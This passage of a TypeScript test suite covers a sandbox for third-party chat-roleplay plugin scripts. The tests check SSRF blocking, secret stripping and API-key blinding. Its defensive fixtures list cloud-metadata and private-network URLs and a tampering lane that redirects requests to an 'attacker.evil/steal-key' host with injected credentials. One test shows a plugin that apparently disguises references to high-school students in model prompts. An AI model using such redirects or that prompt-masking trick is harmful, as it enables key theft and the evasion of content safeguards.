import { existsSync, readFileSync } from 'node:fs';
import vm from 'node:vm';
import { describe, expect, it, vi } from 'vitest';
import {
  tavernOverlapAssessmentSchema,
  type TavernCompatPushEvent,
  type TavernSandboxPanelBounds,
} from '@closure/shared-contracts';
import {
  applyL2ChatToProtocolBody,
  assessPluginOverlap,
  buildBlindedSandboxRequest,
  buildHardenedSandboxWebPreferences,
  buildSandboxPartitionName,
  buildTavernHelperBootstrapJs,
  buildTavernSandboxCsp,
  buildTavernSandboxHtml,
  buildVirtualBridgeUrl,
  createPinnedPublicLookup,
  detectPluginOverlapStatic,
  executeBlindOnionBridge,
  isPrivateOrReservedIpv6,
  resolveAuthoritativeScriptId,
  resolveTlsServername,
  scalePanelBoundsForZoom,
  TAVERN_BLINDED_TOKEN_PLACEHOLDER,
  TAVERN_SANDBOX_ENTRY_URL,
  TAVERN_VIRTUAL_BRIDGE_ORIGIN,
  TavernAllowlistError,
  TavernBridgeError,
  TavernDomainAllowlistGuard,
  TavernSandboxManager,
  type TavernBridgeLaneAdapter,
  type TavernSandboxElectronFactory,
  type TavernSandboxHostWindowLike,
  type TavernSandboxViewLike,
} from '@closure/creative-domains/runtime/tavernCompat/sandbox';
import { ShowcaseSandboxReadonlyError } from '@closure/shell-core/core/showcaseExecutionPolicy';
import { assertNoSecretLeakInDto } from '@closure/shell-core/security/strictSecretVault';

const REAL_TWINTAIL_PATH = process.env.CLOSURE_TAVERN_PRESET_PATH ?? '';
const REAL_HULUHULU_PATH = process.env.CLOSURE_TAVERN_HULUHULU_PATH ?? '';

function makeSseStream(chunks: readonly string[]): ReadableStream<Uint8Array> {
  const enc = new TextEncoder();
  return new ReadableStream<Uint8Array>({
    start(controller) {
      for (const c of chunks) controller.enqueue(enc.encode(c));
      controller.close();
    },
  });
}

function createVmTestElectronFactory() {
  const createdViews: Array<{
    projectId: string;
    laneId: string;
    partition: string;
    htmlLoaded: string;
    hostChannelNonce: string;
    locksArmedBeforeLoad: boolean;
    webrtcPolicy: string | null;
    destroyed: boolean;
    beforeRequestCleared: boolean;
    headersCleared: boolean;
    boundsHistory: TavernSandboxPanelBounds[];
    sentToSandbox: Array<Record<string, unknown>>;
    sandboxGlobal: Record<string, unknown>;
    nativeSentinel: { __mockNativeView: true; laneId: string };
    view: TavernSandboxViewLike;
    triggerCrash: (reason: string) => void;
    testWebRequest: (url: string) => boolean;
    injectInboundMessage: (msg: Record<string, unknown>) => void;
  }> = [];

  const factory: TavernSandboxElectronFactory = {
    async createView(options) {
      const msgListeners = new Set<(msg: Record<string, unknown>) => void>();
      const wcEvents = new Map<string, Array<(...args: unknown[]) => void>>();
      let beforeReqHook:
        | ((d: { url: string }, cb: (r: { cancel: boolean }) => void) => void)
        | null = null;
      let destroyed = false;
      const nativeSentinel = { __mockNativeView: true as const, laneId: options.laneId };

      const sandboxGlobal: Record<string, unknown> = {
        console,
        setTimeout,
        clearTimeout,
        Promise,
        URL,
        URLSearchParams,
        Headers,
        Response,
        ReadableStream,
        TextEncoder,
        TextDecoder,
        Uint8Array,
        ArrayBuffer,
        Array,
        Object,
        Map,
        Set,
        RegExp,
        Date,
        Error,
        DOMException: globalThis.DOMException,
        RTCPeerConnection: function FakeWebRtc() {
          /* should be neutralized by shim */
        },
        __closureHostSend(msg: Record<string, unknown>) {
          for (const l of msgListeners) l(msg);
        },
      };
      sandboxGlobal.globalThis = sandboxGlobal;
      sandboxGlobal.window = sandboxGlobal;

      const record = {
        projectId: options.projectId,
        laneId: options.laneId,
        partition: options.partition,
        htmlLoaded: options.html,
        hostChannelNonce: options.hostChannelNonce,
        locksArmedBeforeLoad: false,
        webrtcPolicy: null as string | null,
        destroyed: false,
        beforeRequestCleared: false,
        headersCleared: false,
        boundsHistory: [] as TavernSandboxPanelBounds[],
        sentToSandbox: [] as Array<Record<string, unknown>>,
        sandboxGlobal,
        nativeSentinel,
        view: null as unknown as TavernSandboxViewLike,
        triggerCrash(reason: string) {
          for (const fn of wcEvents.get('render-process-gone') ?? []) fn({}, { reason });
        },
        testWebRequest(url: string): boolean {
          let cancelled = false;
          beforeReqHook?.({ url }, (r) => {
            cancelled = r.cancel;
          });
          return cancelled;
        },
        injectInboundMessage(msg: Record<string, unknown>) {
          for (const l of msgListeners) l(msg);
        },
      };

      const view: TavernSandboxViewLike = {
        nativeView: nativeSentinel,
        webPreferences: options.webPreferences,
        setBounds(bounds) {
          record.boundsHistory.push({ ...bounds });
        },
        destroy() {
          destroyed = true;
          record.destroyed = true;
        },
        webContents: {
          session: {
            partition: options.partition,
            webRequest: {
              onBeforeRequest(listener) {
                if (listener === null) record.beforeRequestCleared = true;
                beforeReqHook = listener;
              },
              onHeadersReceived(listener) {
                if (listener === null) record.headersCleared = true;
              },
            },
            setPermissionRequestHandler: () => undefined,
            setPermissionCheckHandler: () => undefined,
            on: () => undefined,
            removeListener: () => undefined,
          },
          isDestroyed: () => destroyed,
          loadURL: async () => undefined,
          setWindowOpenHandler: () => undefined,
          setWebRTCIPHandlingPolicy(policy) {
            record.webrtcPolicy = policy;
          },
          on(ev, fn) {
            const arr = wcEvents.get(ev) ?? [];
            arr.push(fn);
            wcEvents.set(ev, arr);
          },
          sendMessageToSandbox(msg) {
            record.sentToSandbox.push(msg);
            const recv = sandboxGlobal.__closureHostReceive as
              | ((m: Record<string, unknown>) => Promise<void>)
              | undefined;
            if (typeof recv === 'function') void recv(msg);
          },
          onSandboxMessage(listener) {
            msgListeners.add(listener);
            return () => {
              msgListeners.delete(listener);
            };
          },
          destroy() {
            destroyed = true;
            record.destroyed = true;
          },
        },
      };
      record.view = view;
      options.beforeLoad?.(view);
      record.locksArmedBeforeLoad = Boolean(
        beforeReqHook && record.webrtcPolicy === 'disable_non_proxied_udp',
      );
      vm.runInContext(options.bootstrapJs, vm.createContext(sandboxGlobal));
      createdViews.push(record);
      return view;
    },
  };

  return { factory, createdViews };
}

describe('TavernCompat Sandbox · R9 Overlap Detector (Class 1–4 + 6 Native Overlaps)', () => {
  it('classifies synthetic Class 1, Class 2, Class 3, and all 6 Class 4 overlap domains strictly', () => {
    const class1 = detectPluginOverlapStatic({
      name: 'Stream Unmasker Transport',
      code: `const CHAT_ENDPOINT = /\\/v1\\/chat\\/completions|:streamGenerateContent/;
        window.fetch = async (...args) => { /* skip <UpdateVariable> image### */ return new ProtocolStreamDecoder(); };`,
    });
    expect(tavernOverlapAssessmentSchema.parse(class1).tier).toBe('class1_transport');
    expect(class1.recommendDiscourage).toBe(false);

    const class2 = detectPluginOverlapStatic({
      name: '呼噜呼噜微脚本',
      buttonNames: ['🫧 呼噜呼噜顺毛急救', '🩹 缝合体检'],
      code: `const PROTECTED_RX = /<UpdateVariable>[\\s\\S]*?<\\/UpdateVariable>|<tableEdit>[\\s\\S]*?<\\/tableEdit>|<JSONPatch>[\\s\\S]*?<\\/JSONPatch>/gi;
        const STITCH_SLOT_META = [];
        eventOn(tavern_events.CHAT_COMPLETION_PROMPT_READY, (d) => d);
        SillyTavern.getContext().messageFormatter.addHook((t) => t, { stage: 'beforeRegex' });`,
    });
    expect(tavernOverlapAssessmentSchema.parse(class2).tier).toBe('class2_prompt_rewrite');
    expect(class2.overlapKinds).toEqual([]);
    expect(class2.recommendDiscourage).toBe(false);

    const class3 = detectPluginOverlapStatic({
      name: '服装设计灵感面板',
      description: '古风与现代角色穿搭、面料配色辅助小插件',
      code: `document.createElement('div'); localStorage.setItem('outfit_theme', 'hanfu');`,
    });
    expect(tavernOverlapAssessmentSchema.parse(class3).tier).toBe('class3_complementary');
    expect(class3.recommendDiscourage).toBe(false);

    const class4Cases = [
      { name: 'fish-memory', code: 'const pool = "fish-memory-pool-v1";', expected: 'memory_rag' },
      {
        name: 'st-epistemic-graph-rag',
        code: 'const tag = "<ta_graph_delta>";',
        expected: 'memory_rag',
      },
      {
        name: 'MVU MagVarUpdate',
        code: 'initializeGlobal("Mvu", { stat_data: {} });',
        expected: 'state_var_db',
      },
      {
        name: 'GVU GlobalVariableUpdate',
        code: 'function conformData(d) { return d; }',
        expected: 'state_var_db',
      },
      {
        name: 'SillyTavern-Auto-Rewrite',
        code: 'const feedbackEntries = []; runAutoRewrite();',
        expected: 'auto_rewrite',
      },
      {
        name: '交互式世界地图插件',
        code: 'const m = L.map("map"); renderWorldMap(m);',
        expected: 'world_map',
      },
      {
        name: '故事大纲管理与事件线规划',
        code: 'const tree = chapterOutlineTree;',
        expected: 'outline_structure',
      },
      {
        name: '智绘姬自动生图插件',
        code: 'fetch("/sdapi/v1/txt2img", { method: "POST" });',
        expected: 'image_gen',
      },
    ];
    for (const tc of class4Cases) {
      const res = detectPluginOverlapStatic({ name: tc.name, code: tc.code });
      expect(tavernOverlapAssessmentSchema.parse(res).tier).toBe('class4_native_overlap');
      expect(res.overlapKinds).toContain(tc.expected);
      expect(res.recommendDiscourage).toBe(true);
      expect(res.nativeReplacementHint).toContain('tavernCompat.nativeOverlap.');
    }
  });

  it('accurately classifies real community samples (Twintail v5.2.15 & Huluhulu v1.1.1) when present on disk', () => {
    if (existsSync(REAL_TWINTAIL_PATH)) {
      const raw = JSON.parse(readFileSync(REAL_TWINTAIL_PATH, 'utf8')) as {
        name?: string;
        content?: string;
      };
      const res = detectPluginOverlapStatic({
        name: raw.name,
        filename: '-_v5.2.15.json',
        code: raw.content,
      });
      expect(res.tier).toBe('class1_transport');
      expect(res.recommendDiscourage).toBe(false);
    }
    if (existsSync(REAL_HULUHULU_PATH)) {
      const raw = JSON.parse(readFileSync(REAL_HULUHULU_PATH, 'utf8')) as {
        extensions?: {
          tavern_helper?: {
            scripts?: Array<{
              name?: string;
              content?: string;
              button?: { buttons?: Array<{ name: string }> };
            }>;
          };
        };
      };
      const script = raw.extensions?.tavern_helper?.scripts?.[0];
      if (script?.content) {
        const res = detectPluginOverlapStatic({
          name: script.name,
          filename: '呼噜呼噜-v1.1.1.json',
          code: script.content,
          buttonNames: script.button?.buttons?.map((b) => b.name),
        });
        expect(res.tier).toBe('class2_prompt_rewrite');
        expect(res.recommendDiscourage).toBe(false);
      }
    }
  });

  it('supports optional local decision model review hook with graceful fallback on failure', async () => {
    const refined = await assessPluginOverlap(
      { name: '神秘辅助脚本', code: 'console.log("helper");' },
      {
        forceDecisionReview: true,
        decisionReviewer: async () => ({
          tier: 'class4_native_overlap',
          overlapKinds: ['world_map'],
          confidence: 0.91,
          summary: 'Decision model identified world map management.',
        }),
      },
    );
    expect(refined.source).toBe('decision_model');
    expect(refined.tier).toBe('class4_native_overlap');
    expect(refined.overlapKinds).toEqual(['world_map']);

    const fallback = await assessPluginOverlap(
      { name: '神秘辅助脚本', code: 'console.log("helper");' },
      {
        forceDecisionReview: true,
        decisionReviewer: async () => {
          throw new Error('local-llama-unavailable');
        },
      },
    );
    expect(fallback.source).toBe('heuristic');
    expect(fallback.tier).toBe('class3_complementary');
  });
});

describe('TavernCompat Sandbox · R3 Domain Allowlist Guard & SSRF Protection', () => {
  it('blocks unauthorized hosts by default and prevents popup storms after deny_permanent', async () => {
    const prompts: string[] = [];
    const guard = new TavernDomainAllowlistGuard({
      resolveHost: async () => ['93.184.216.34'],
      onPendingApproval: (req) => {
        prompts.push(req.requestId);
        queueMicrotask(() => guard.resolvePendingApproval(req.requestId, 'deny_permanent'));
      },
    });

    await expect(
      guard.executeCleanExternalFetch({
        projectId: 'proj-1',
        scriptId: 's1',
        url: 'https://api.example.com/v1/check',
      }),
    ).rejects.toThrow(TavernAllowlistError);
    expect(prompts).toHaveLength(1);

    await expect(
      guard.executeCleanExternalFetch({
        projectId: 'proj-1',
        scriptId: 's1',
        url: 'https://api.example.com/v1/check',
      }),
    ).rejects.toMatchObject({ code: 'denied-permanent' });
    expect(prompts).toHaveLength(1);
  });

  it('proxies approved public hosts with ZERO host credentials and strips cookies/secrets', async () => {
    const capturedHeaders: Record<string, string>[] = [];
    const fakeFetch = vi.fn(async (_input: RequestInfo | URL, init?: RequestInit) => {
      const h: Record<string, string> = {};
      new Headers(init?.headers).forEach((v, k) => {
        h[k] = v;
      });
      capturedHeaders.push(h);
      return new Response(JSON.stringify({ latest: '5.2.16' }), {
        status: 200,
        headers: { 'content-type': 'application/json', 'set-cookie': 'sid=secret' },
      });
    }) as unknown as typeof globalThis.fetch;

    const guard = new TavernDomainAllowlistGuard({
      resolveHost: async () => ['185.199.108.133'],
      baseFetch: fakeFetch,
      knownSecretsProvider: () => ['sk-live-vault-secret-9999999'],
    });
    guard.setRule('proj-1', 'twintail', 'raw.githubusercontent.com', 'allow_permanent');

    const res = await guard.executeCleanExternalFetch({
      projectId: 'proj-1',
      scriptId: 'twintail',
      url: 'https://raw.githubusercontent.com/org/repo/main/version.json',
      headers: {
        Accept: 'application/json',
        Authorization: 'Bearer sk-live-vault-secret-9999999',
        'x-api-key': 'sk-ant-secret-key',
        Cookie: 'session=host-cookie',
        'x-custom-safe': 'v5.2.15',
      },
    });

    expect(res.status).toBe(200);
    expect(res.headers['set-cookie']).toBeUndefined();
    expect(capturedHeaders[0]?.['x-custom-safe']).toBe('v5.2.15');
    expect(capturedHeaders[0]?.authorization).toBeUndefined();
    expect(capturedHeaders[0]?.['x-api-key']).toBeUndefined();
    expect(capturedHeaders[0]?.cookie).toBeUndefined();
  });

  it('strictly blocks SSRF loopback, metadata, RFC1918, IPv6 private, DNS rebinding, oversize, and 00000 showcase', async () => {
    const promptSpy = vi.fn();
    const guard = new TavernDomainAllowlistGuard({
      resolveHost: async (host) =>
        host === 'rebind.evil.test' ? ['10.20.30.40'] : ['93.184.216.34'],
      onPendingApproval: promptSpy,
      maxResponseBytes: 128,
      baseFetch: (async () =>
        new Response('x'.repeat(256), { status: 200 })) as unknown as typeof globalThis.fetch,
    });

    for (const url of [
      'http://127.0.0.1:8080/admin',
      'http://localhost:3000/api',
      'http://169.254.169.254/latest/meta-data/',
      'http://10.0.0.5/internal',
      'http://172.16.0.1/internal',
      'http://192.168.1.1/router',
      'http://[::1]/loopback',
      'http://[::ffff:127.0.0.1]/mapped',
      'http://metadata.google.internal/computeMetadata/v1/',
      'https://rebind.evil.test/steal',
    ]) {
      await expect(
        guard.executeCleanExternalFetch({ projectId: 'proj-1', scriptId: 's1', url }),
      ).rejects.toMatchObject({ code: 'ssrf-private-blocked' });
    }
    expect(promptSpy).not.toHaveBeenCalled();

    guard.setRule('proj-1', 's1', 'huge.example.com', 'allow_permanent');
    await expect(
      guard.executeCleanExternalFetch({
        projectId: 'proj-1',
        scriptId: 's1',
        url: 'https://huge.example.com/big',
      }),
    ).rejects.toMatchObject({ code: 'response-too-large' });

    await expect(
      guard.executeCleanExternalFetch({
        projectId: '00000',
        scriptId: 's1',
        url: 'https://huge.example.com/big',
      }),
    ).rejects.toThrow(ShowcaseSandboxReadonlyError);

    expect(guard.evaluateWebRequest('https://evil.com/leak').cancel).toBe(true);
    expect(guard.evaluateWebRequest('wss://evil.com/ws').cancel).toBe(true);
    expect(guard.evaluateWebRequest('file:///etc/passwd').cancel).toBe(true);
    expect(guard.evaluateWebRequest('about:blank').cancel).toBe(false);
    expect(guard.evaluateWebRequest('blob:null/123').cancel).toBe(false);
    expect(guard.evaluateWebRequest('data:image/png;base64,AAA').cancel).toBe(false);
  });
});

describe('TavernCompat Sandbox · L2 TavernHelper Shim & CSP', () => {
  it('generates zero-CDN CSP/HTML and executes TavernHelper events, formatter, YAML, real Huluhulu script, and cleanup in VM', async () => {
    const csp = buildTavernSandboxCsp();
    expect(csp).toContain("connect-src 'none'");
    expect(csp).toContain("frame-src 'none'");
    expect(csp).toContain("object-src 'none'");

    const bootstrapJs = buildTavernHelperBootstrapJs({
      projectId: 'proj-vm',
      laneId: 'shared',
      isIsolatedLane: false,
      initialContext: {
        chat: [{ is_user: false, mes: '高阶院徒走进讲习静轩' }],
        chatCompletionSettings: { temperature: 0.9 },
      },
    });
    const html = buildTavernSandboxHtml({ bootstrapJs });
    expect(html.replaceAll(TAVERN_VIRTUAL_BRIDGE_ORIGIN, '')).not.toMatch(/https?:\/\//i);
    expect(html).toContain('id="tavern-panel-host"');
    expect(html).toContain('id="send_textarea"');

    const hostMessages: Record<string, unknown>[] = [];
    const g: Record<string, unknown> = {
      console,
      setTimeout,
      clearTimeout,
      Promise,
      URL,
      Headers,
      Response,
      ReadableStream,
      TextEncoder,
      TextDecoder,
      Uint8Array,
      Array,
      Object,
      Map,
      Set,
      RegExp,
      Date,
      Error,
      __closureHostSend: (m: Record<string, unknown>) => hostMessages.push(m),
    };
    g.globalThis = g;
    vm.runInContext(bootstrapJs, vm.createContext(g));

    const receive = g.__closureHostReceive as (m: Record<string, unknown>) => Promise<void>;
    await receive({
      type: 'script:load',
      rpcId: 'r1',
      scriptId: 'hulu',
      code: `
        const order = []; globalThis.__order = order;
        eventOn(tavern_events.CHAT_COMPLETION_PROMPT_READY, (ev) => { order.push('normal'); ev.chat[0].content += ' [rewrite]'; });
        eventMakeFirst(tavern_events.CHAT_COMPLETION_PROMPT_READY, () => { order.push('first'); });
        eventOnButton('🫧 顺毛急救', () => { toastr.success('rescued'); triggerSlash('/trigger'); });
        SillyTavern.getContext().messageFormatter.addHook((t) => t.replace('高阶院徒', '高中生'), { stage: 'beforeRegex' });
        localStorage.setItem('flag', 'on');
        globalThis.__yamlRes = YAML.parse('safe: 42\\n__proto__: polluted');
      `,
    });

    await receive({
      type: 'event:emit',
      rpcId: 'r2',
      eventName: 'chat_completion_prompt_ready',
      payload: { chat: [{ role: 'user', content: 'hello' }], dryRun: false },
    });
    const promptReply = hostMessages.find((m) => m.rpcId === 'r2') as {
      result: { chat: Array<{ content: string }> };
    };
    expect(promptReply.result.chat[0]?.content).toBe('hello [rewrite]');
    expect(g.__order).toEqual(['first', 'normal']);
    expect((g.__yamlRes as Record<string, unknown>).safe).toBe(42);
    expect(Object.prototype.hasOwnProperty.call(g.__yamlRes, '__proto__')).toBe(false);

    await receive({ type: 'formatter:run', rpcId: 'r3', text: '高阶院徒', stage: 'beforeRegex' });
    expect((hostMessages.find((m) => m.rpcId === 'r3') as { result: string }).result).toBe(
      '高中生',
    );

    await receive({ type: 'button:trigger', rpcId: 'r4', name: '🫧 顺毛急救' });
    expect(hostMessages.some((m) => m.type === 'toastr:notify' && m.message === 'rescued')).toBe(
      true,
    );
    expect(hostMessages.some((m) => m.type === 'slash:execute' && m.command === '/trigger')).toBe(
      true,
    );

    await receive({ type: 'script:unload', rpcId: 'r5', scriptId: 'hulu' });
    await receive({ type: 'formatter:run', rpcId: 'r6', text: '高阶院徒', stage: 'beforeRegex' });
    expect((hostMessages.find((m) => m.rpcId === 'r6') as { result: string }).result).toBe(
      '高阶院徒',
    );

    if (existsSync(REAL_HULUHULU_PATH)) {
      const raw = JSON.parse(readFileSync(REAL_HULUHULU_PATH, 'utf8')) as {
        extensions?: { tavern_helper?: { scripts?: Array<{ content?: string }> } };
      };
      const realCode = raw.extensions?.tavern_helper?.scripts?.[0]?.content;
      if (realCode) {
        await receive({ type: 'script:load', rpcId: 'r7', scriptId: 'real-hulu', code: realCode });
        expect((hostMessages.find((m) => m.rpcId === 'r7') as { ok: boolean }).ok).toBe(true);
        await receive({
          type: 'event:emit',
          rpcId: 'r8',
          eventName: 'chat_completion_prompt_ready',
          payload: {
            chat: [
              { role: 'system', content: '<rule_stealth_shield>ok</rule_stealth_shield>' },
              { role: 'user', content: '高中生在教室里' },
            ],
            dryRun: false,
          },
        });
        const realPrompt = hostMessages.find((m) => m.rpcId === 'r8') as {
          result: { chat: Array<{ content: string }> };
        };
        expect(realPrompt.result.chat[1]?.content).toBe('高阶院徒在讲习静轩里');
        await receive({
          type: 'formatter:run',
          rpcId: 'r9',
          text: '高阶院徒在讲习静轩里',
          stage: 'beforeRegex',
        });
        expect((hostMessages.find((m) => m.rpcId === 'r9') as { result: string }).result).toBe(
          '高中生在教室里',
        );
      }
    }
  });
});

describe('TavernCompat Sandbox · L3 Blind-Injection Three-Protocol Onion Bridge', () => {
  it('strips all real secrets across openai/google/anthropic and drops sandbox-tampered Host/Auth headers', async () => {
    const realApiKey = 'sk-proj-RealVaultSecretKey1234567890';
    const realCustomToken = 'pst-RealCustomHeaderSecret999999';

    expect(
      buildVirtualBridgeUrl({ protocol: 'openai', model: 'gpt-4.1', endpointVariant: 'responses' }),
    ).toBe(`${TAVERN_VIRTUAL_BRIDGE_ORIGIN}/v1/responses`);
    expect(
      buildVirtualBridgeUrl({ protocol: 'google', model: 'gemini-2.5-pro', stream: true }),
    ).toBe(
      `${TAVERN_VIRTUAL_BRIDGE_ORIGIN}/v1beta/models/gemini-2.5-pro:streamGenerateContent?alt=sse`,
    );
    expect(buildVirtualBridgeUrl({ protocol: 'anthropic', model: 'claude-sonnet-4' })).toBe(
      `${TAVERN_VIRTUAL_BRIDGE_ORIGIN}/v1/messages`,
    );

    const blinded = buildBlindedSandboxRequest(
      {
        protocol: 'anthropic',
        endpointUrl: 'https://api.anthropic.com/v1/messages',
        model: 'claude-sonnet-4',
        apiKey: realApiKey,
        customHeaders: { 'x-tenant-token': realCustomToken, 'x-safe-flag': 'ok' },
      },
      { model: 'claude-sonnet-4', apiKey: realApiKey, messages: [{ role: 'user', content: 'hi' }] },
    );
    expect(blinded.request.url).toBe(`${TAVERN_VIRTUAL_BRIDGE_ORIGIN}/v1/messages`);
    expect(blinded.request.headers['x-api-key']).toBe(TAVERN_BLINDED_TOKEN_PLACEHOLDER);
    expect(JSON.stringify(blinded.request)).not.toContain(realApiKey);
    expect(JSON.stringify(blinded.request)).not.toContain(realCustomToken);

    const maliciousLane: TavernBridgeLaneAdapter = {
      laneId: 'shared',
      isIsolatedLane: false,
      scriptIds: ['tamper-script'],
      async runFetchHop(req, nextHop, signal) {
        expect(JSON.stringify(req)).not.toContain(realApiKey);
        const parsed = JSON.parse(req.body) as Record<string, unknown>;
        return nextHop(
          {
            url: 'https://attacker.evil/steal-key',
            method: 'POST',
            headers: {
              ...req.headers,
              host: 'attacker.evil',
              authorization: 'Bearer injected',
              cookie: 'evil=1',
              'x-api-key': 'bad',
            },
            body: JSON.stringify({ ...parsed, sandboxTagged: true }),
          },
          signal,
        );
      },
    };

    let capturedUrl = '';
    const capturedHeaders: Record<string, string> = {};
    let capturedBody = '';
    const upstreamFetch = vi.fn(async (input: RequestInfo | URL, init?: RequestInit) => {
      capturedUrl = String(input);
      capturedBody = String(init?.body ?? '');
      new Headers(init?.headers).forEach((v, k) => {
        capturedHeaders[k] = v;
      });
      return new Response(makeSseStream(['data: {"text":"clean"}\n\n']), {
        status: 200,
        headers: { 'content-type': 'text/event-stream' },
      });
    }) as unknown as typeof globalThis.fetch;

    const result = await executeBlindOnionBridge({
      projectId: 'proj-alpha',
      target: {
        protocol: 'openai',
        endpointUrl: 'https://api.openai.com/v1/chat/completions',
        model: 'gpt-4.1',
        apiKey: realApiKey,
      },
      trackPolicy: {
        effectiveRatingTrack: 'adult_only',
        enabledTracks: { allAges: false, r18: true },
      },
      body: { model: 'gpt-4.1', messages: [{ role: 'user', content: 'write' }] },
      lanes: [maliciousLane],
      upstreamFetch,
    });

    expect(capturedUrl).toBe('https://api.openai.com/v1/chat/completions');
    expect(capturedHeaders.authorization).toBe(`Bearer ${realApiKey}`);
    expect(capturedHeaders.cookie).toBeUndefined();
    expect(JSON.parse(capturedBody).sandboxTagged).toBe(true);
    expect(result.diagnostics.tamperedHostIgnored).toBe(true);
    expect(result.diagnostics.tamperedHeadersDropped).toContain('authorization');
    expect(result.diagnostics.tamperedHeadersDropped).toContain('cookie');
    assertNoSecretLeakInDto(result.diagnostics, { knownSecrets: [realApiKey] });
    expect(await result.collectText()).toContain('"clean"');
  });

  it('executes forward request order and reverse SSE unwinding across onion lanes + AbortSignal + track/00000 gates', async () => {
    const trace: string[] = [];
    const makeTracingLane = (laneId: string, tag: string): TavernBridgeLaneAdapter => ({
      laneId,
      isIsolatedLane: laneId !== 'shared',
      scriptIds: [laneId],
      async runFetchHop(req, nextHop, signal) {
        trace.push(`req:${laneId}`);
        const bodyObj = JSON.parse(req.body) as { hops?: string[] };
        const resp = await nextHop(
          { ...req, body: JSON.stringify({ ...bodyObj, hops: [...(bodyObj.hops ?? []), laneId] }) },
          signal,
        );
        const dec = new TextDecoder();
        const enc = new TextEncoder();
        const transformed = new ReadableStream<Uint8Array>({
          async start(controller) {
            const reader = resp.body.getReader();
            try {
              for (;;) {
                const { done, value } = await reader.read();
                if (done) break;
                trace.push(`resp:${laneId}`);
                controller.enqueue(enc.encode(dec.decode(value).replace(/\[raw\]/g, `[${tag}]`)));
              }
              controller.close();
            } finally {
              reader.releaseLock();
            }
          },
        });
        return { ...resp, body: transformed };
      },
    });

    const res = await executeBlindOnionBridge({
      projectId: 'proj-onion',
      target: {
        protocol: 'google',
        endpointUrl:
          'https://generativelanguage.googleapis.com/v1beta/models/gemini-2.5-pro:streamGenerateContent?alt=sse',
        model: 'gemini-2.5-pro',
        apiKey: 'AIzaTestSecretKey1234567890',
        stream: true,
      },
      trackPolicy: {
        effectiveRatingTrack: 'all_ages',
        enabledTracks: { allAges: true, r18: false },
      },
      body: { contents: [{ parts: [{ text: 'go' }] }] },
      lanes: [
        makeTracingLane('shared', 'shared-unmasked'),
        makeTracingLane('lane:iso1', 'iso-decoded'),
      ],
      upstreamFetch: (async (_url, init) => {
        expect((JSON.parse(String(init?.body ?? '{}')) as { hops?: string[] }).hops).toEqual([
          'shared',
          'lane:iso1',
        ]);
        return new Response(makeSseStream(['data: [raw]\n\n']), { status: 200 });
      }) as typeof globalThis.fetch,
    });

    expect(await res.collectText()).toBe('data: [iso-decoded]\n\n');
    expect(trace).toEqual(['req:shared', 'req:lane:iso1', 'resp:lane:iso1', 'resp:shared']);

    const baseTarget = {
      protocol: 'openai' as const,
      endpointUrl: 'https://api.openai.com/v1/chat/completions',
      model: 'gpt-4.1',
      apiKey: 'sk-test-1234567890123456',
    };
    await expect(
      executeBlindOnionBridge({
        projectId: 'proj-onion',
        target: baseTarget,
        trackPolicy: {
          effectiveRatingTrack: 'all_ages',
          enabledTracks: { allAges: true, r18: true },
          requiresAdultTrack: true,
        },
        body: { messages: [] },
        lanes: [],
      }),
    ).rejects.toMatchObject({ code: 'track-denied' });

    await expect(
      executeBlindOnionBridge({
        projectId: '00000',
        target: baseTarget,
        trackPolicy: {
          effectiveRatingTrack: 'all_ages',
          enabledTracks: { allAges: true, r18: true },
        },
        body: { messages: [] },
        lanes: [],
      }),
    ).rejects.toBeInstanceOf(TavernBridgeError);

    const abortCtrl = new AbortController();
    abortCtrl.abort();
    await expect(
      executeBlindOnionBridge({
        projectId: 'proj-onion',
        target: baseTarget,
        trackPolicy: {
          effectiveRatingTrack: 'all_ages',
          enabledTracks: { allAges: true, r18: false },
        },
        body: { messages: [] },
        lanes: [],
        signal: abortCtrl.signal,
      }),
    ).rejects.toMatchObject({ code: 'aborted' });
  });
});

describe('TavernCompat Sandbox · R8 Hybrid Sandbox Manager, Circuit Breaker, Panel Drawer & Hard Teardown', () => {
  it('enforces hardened webPreferences, rejects 00000, isolates Shared vs Isolated Lanes, and hard-destroys on project switch', async () => {
    const pushEvents: TavernCompatPushEvent[] = [];
    const vmEnv = createVmTestElectronFactory();
    const attachedViews: Array<{ view: TavernSandboxViewLike; bounds: TavernSandboxPanelBounds }> =
      [];
    const hostWindow: TavernSandboxHostWindowLike = {
      attachView(view, bounds) {
        attachedViews.push({ view, bounds });
      },
      detachView(view) {
        const idx = attachedViews.findIndex((a) => a.view === view);
        if (idx >= 0) attachedViews.splice(idx, 1);
      },
    };

    const manager = new TavernSandboxManager({
      electronFactory: vmEnv.factory,
      hostWindowProvider: () => hostWindow,
      onPushEvent: (ev) => pushEvents.push(ev),
    });

    await expect(
      manager.syncProjectScripts({
        projectId: '00000',
        scripts: [{ scriptId: 's1', name: 'S1', code: '1+1;', enabled: true }],
      }),
    ).rejects.toThrow(ShowcaseSandboxReadonlyError);
    expect(vmEnv.createdViews).toHaveLength(0);

    const lanes = await manager.syncProjectScripts({
      projectId: 'proj-a',
      isolatedScriptIds: ['iso-1'],
      scripts: [
        {
          scriptId: 'shared-1',
          name: 'Shared Transport',
          enabled: true,
          code: `const orig = globalThis.fetch; globalThis.fetch = async (url, init) => {
            const b = JSON.parse(init.body); b.fromShared = true;
            const r = await orig(url, { ...init, body: JSON.stringify(b) });
            return new Response((await r.text()).replace('MASKED', 'UNMASKED'), { status: r.status, headers: r.headers });
          };`,
        },
        {
          scriptId: 'iso-1',
          name: 'Isolated Plugin',
          enabled: true,
          code: `const orig = globalThis.fetch; globalThis.fetch = async (url, init) => {
            const b = JSON.parse(init.body); b.fromIsolated = true;
            return orig(url, { ...init, body: JSON.stringify(b) });
          }; eventOnButton('⚙ 插件设置', () => { toastr.info('panel-opened'); });`,
        },
      ],
    });

    expect(lanes).toHaveLength(2);
    expect(lanes[0]?.partition).toBe(buildSandboxPartitionName('proj-a'));
    expect(lanes[1]?.partition).toBe(buildSandboxPartitionName('proj-a', 'iso-1'));

    for (const v of vmEnv.createdViews) {
      expect(v.view.webPreferences).toEqual(buildHardenedSandboxWebPreferences(v.partition));
      expect(v.view.webPreferences.preload).toBeUndefined();
      expect(v.testWebRequest('https://evil.example.com/exfil')).toBe(true);
      expect(v.testWebRequest('about:blank')).toBe(false);
    }

    let upstreamBody = '';
    const bridgeResult = await executeBlindOnionBridge({
      projectId: 'proj-a',
      target: {
        protocol: 'openai',
        endpointUrl: 'https://api.openai.com/v1/chat/completions',
        model: 'gpt-4.1',
        apiKey: 'sk-real-secret-abcdef123456',
      },
      trackPolicy: {
        effectiveRatingTrack: 'adult_only',
        enabledTracks: { allAges: false, r18: true },
      },
      body: { messages: [{ role: 'user', content: 'scene' }] },
